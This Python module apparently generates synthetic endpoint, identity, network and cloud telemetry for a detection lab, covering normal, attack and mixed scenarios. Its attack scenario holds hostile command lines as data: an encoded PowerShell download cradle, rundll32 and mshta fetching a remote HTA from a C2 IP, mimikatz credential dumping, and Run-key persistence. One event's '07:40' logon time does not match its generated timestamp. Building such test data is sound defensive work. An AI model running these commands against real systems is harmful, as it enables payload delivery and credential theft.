"""Synthetic XDR-style telemetry generator (deterministic, seed 42).

Generates invented endpoint / identity / network / cloud telemetry for
three scenarios: a normal day, an attack day, and a mixed day. Nothing
here comes from a real system; hostnames, users, IPs and hashes are
invented for the lab.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta

from .models import EndpointEvent, KNOWN_BAD_HASHES

BASE = datetime(2026, 12, 7, 8, 0, 0)
BAD_HASH = sorted(KNOWN_BAD_HASHES)[0]
C2_IP = "185.220.101.47"
INTERNAL_HOSTS = ["WS-001", "WS-002", "WS-003", "WS-004", "WS-005",
                  "WS-006", "WS-007", "WS-008", "WS-009", "WS-010"]
ATTACK_HOST = "WS-014"
ATTACK_USER = "jdoe"
ATTACK_IP = "10.0.4.14"


def _ts(minutes: int) -> str:
    return (BASE + timedelta(minutes=minutes)).isoformat(timespec="seconds")


def _ev(eid, minutes, host, user, source, event_type, **kw):
    return EndpointEvent(
        event_id=eid, timestamp=_ts(minutes), host=host, user=user,
        source=source, event_type=event_type, **kw,
    )


def _normal_events(rng: random.Random) -> list[EndpointEvent]:
    """Benign day: office work on 5 hosts, no attack patterns."""
    events, n = [], 0

    def add(*a, **kw):
        nonlocal n
        n += 1
        events.append(_ev(f"EVT-{n:04d}", *a, **kw))

    for i, host in enumerate(["WS-001", "WS-002", "WS-003", "WS-004", "WS-005"]):
        user = ["asmith", "bjones", "ckumar", "dlee", "egarcia"][i]
        # Interactive logon, morning.
        add(5 + i * 3, host, user, "identity", "logon",
            logon_type="Interactive", details="Morning logon at office workstation")
        # Normal apps.
        add(12 + i * 4, host, user, "endpoint", "process",
            process_name="outlook.exe", parent_process="explorer.exe",
            command_line="outlook.exe", integrity="Medium")
        add(20 + i * 4, host, user, "endpoint", "process",
            process_name="chrome.exe", parent_process="explorer.exe",
            command_line="chrome.exe --new-window https://intranet.example.local",
            integrity="Medium")
        # Benign PowerShell: no encoded command, no download cradle.
        add(35 + i * 5, host, user, "endpoint", "process",
            process_name="powershell.exe", parent_process="explorer.exe",
            command_line="powershell.exe -NoProfile -Command Get-Service",
            integrity="Medium")
        # Normal web browsing to a corporate IP (irregular timing).
        for j, gap in enumerate((7, 23, 11)):
            add(50 + i * 5 + sum((7, 23, 11)[: j + 1]), host, user, "network",
                "network", process_name="chrome.exe",
                dst_ip="93.184.216.34", dst_port=443,
                details="HTTPS browsing to a public website")
        # One SMB connection to the file server only (not lateral movement).
        add(90 + i * 3, host, user, "network", "network",
            process_name="explorer.exe", dst_ip="10.0.1.20", dst_port=445,
            details="SMB to the file server FILE-01")
        # Normal cloud logon from the office IP.
        add(15 + i * 3, host, user, "cloud", "cloud_logon",
            logon_type="Cloud", dst_ip="10.0.1.5",
            details="Microsoft 365 sign-in from office network")
        # Benign file write with a hash that is NOT on the known-bad list.
        add(70 + i * 4, host, user, "endpoint", "file",
            process_name="chrome.exe",
            file_path=r"C:\Users\%s\Downloads\report.pdf" % user,
            file_hash="f" * 64, details="Downloaded quarterly report PDF")
    return events


def _attack_events() -> list[EndpointEvent]:
    """Attack day on WS-014 / jdoe: 6 distinct techniques (MITRE-mapped).

    1. T1059.001 PowerShell -enc + rundll32 + mshta (suspicious process)
    2. T1003.001 LSASS credential dumping
    3. T1021.002 lateral movement: SMB/WinRM to 5 hosts
    4. T1071.001 beaconing: 8 connections, exactly 60 s apart, to one C2 IP
    5. T1105 known-bad file hash
    6. T1068 privilege escalation: SYSTEM-integrity child of explorer.exe
    """
    events, n = [], 0

    def add(*a, **kw):
        nonlocal n
        n += 1
        events.append(_ev(f"ATK-{n:04d}", *a, **kw))

    h, u = ATTACK_HOST, ATTACK_USER
    # Initial access / logon, then the attack chain.
    add(100, h, u, "identity", "logon", logon_type="RemoteInteractive",
        details="RDP logon outside normal hours (07:40 is before shift)")
    add(102, h, u, "cloud", "cloud_logon", logon_type="Cloud", dst_ip=C2_IP,
        details="Cloud sign-in from unfamiliar external IP 185.220.101.47")
    # 1. Suspicious process execution.
    add(105, h, u, "endpoint", "process", process_name="powershell.exe",
        parent_process="explorer.exe",
        command_line="powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
        integrity="Medium", details="Encoded PowerShell command (-enc)")
    add(107, h, u, "endpoint", "process", process_name="rundll32.exe",
        parent_process="powershell.exe",
        command_line="rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \"",
        integrity="Medium", details="rundll32 with javascript payload")
    add(109, h, u, "endpoint", "process", process_name="mshta.exe",
        parent_process="rundll32.exe",
        command_line="mshta.exe http://185.220.101.47/payload.hta",
        integrity="Medium", details="mshta fetching remote HTA from C2 IP")
    # 5. Known-bad hash dropped by the payload.
    add(110, h, u, "endpoint", "file", process_name="mshta.exe",
        file_path=r"C:\Users\jdoe\AppData\Local\Temp\update.exe",
        file_hash=BAD_HASH, details="Dropped binary matches synthetic known-bad hash list")
    # 6. Privilege escalation: SYSTEM child of a user process.
    add(112, h, u, "endpoint", "process", process_name="update.exe",
        parent_process="explorer.exe",
        command_line=r"C:\Users\jdoe\AppData\Local\Temp\update.exe",
        integrity="SYSTEM", details="Untrusted binary running at SYSTEM integrity")
    add(113, h, u, "endpoint", "registry", process_name="update.exe",
        registry_key=r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Update",
        details="Persistence via Run registry key")
    # 2. Credential dumping: LSASS access.
    add(118, h, u, "endpoint", "process", process_name="mimikatz.exe",
        parent_process="update.exe",
        command_line="mimikatz.exe sekurlsa::logonpasswords",
        integrity="SYSTEM", details="Credential dumping tool accessing LSASS memory")
    add(119, h, u, "endpoint", "process", process_name="update.exe",
        parent_process="mimikatz.exe",
        command_line="update.exe --dump-lsass",
        integrity="SYSTEM", details="Process opening lsass.exe memory")
    # 3. Lateral movement: SMB + WinRM to 5 distinct internal hosts.
    for i, target in enumerate(["10.0.4.21", "10.0.4.22", "10.0.4.23", "10.0.4.24", "10.0.4.25"]):
        add(130 + i * 4, h, u, "network", "network", process_name="update.exe",
            dst_ip=target, dst_port=445 if i % 2 == 0 else 5985,
            details="SMB/WinRM connection to internal host %s" % target)
    # 4. Beaconing: 8 connections, exactly 60 seconds apart, same C2 IP.
    for i in range(8):
        add(160 + i, h, u, "network", "network", process_name="update.exe",
            dst_ip=C2_IP, dst_port=443,
            details="Outbound HTTPS beacon to 185.220.101.47 (60 s interval)")
    return events


def _mixed_events() -> list[EndpointEvent]:
    """Mixed day: the normal day plus a reduced attack chain on WS-014.

    Contains 4 of the 6 attack techniques: suspicious process, lateral
    movement (3 hosts), beaconing (6 connections), known-bad hash.
    Credential dumping and privilege escalation are NOT in this dataset.
    """
    events = _normal_events(random.Random(42))
    n = len(events)

    def renumber(ev_list):
        out = []
        for i, ev in enumerate(ev_list, start=1):
            ev.event_id = f"EVT-{i:04d}"
            out.append(ev)
        return out

    attack = _attack_events()
    keep = [e for e in attack if e.event_id in {
        "ATK-0001", "ATK-0002", "ATK-0003", "ATK-0004", "ATK-0005",
        "ATK-0006", "ATK-0013", "ATK-0014", "ATK-0015", "ATK-0016",
        "ATK-0017", "ATK-0018", "ATK-0019", "ATK-0020", "ATK-0021",
    }]
    # The kept IDs above are the logon/cloud logon, the 3 suspicious
    # processes, the bad-hash file, 3 of the lateral-movement connections
    # and the first 6 beacons — 15 events in total.
    return renumber(events + keep)


def generate(scenario: str, seed: int = 42) -> list[EndpointEvent]:
    """Generate one scenario's events. ``scenario`` is normal | attack | mixed."""
    rng = random.Random(seed)
    if scenario == "normal":
        return _normal_events(rng)
    if scenario == "attack":
        return _attack_events()
    if scenario == "mixed":
        return _mixed_events()
    raise ValueError(f"Unknown scenario: {scenario!r}")


def events_to_json(events: list[EndpointEvent]) -> str:
    return json.dumps([e.as_dict() for e in events], indent=2)


def events_from_json(text: str) -> list[EndpointEvent]:
    return [EndpointEvent.from_dict(d) for d in json.loads(text)]
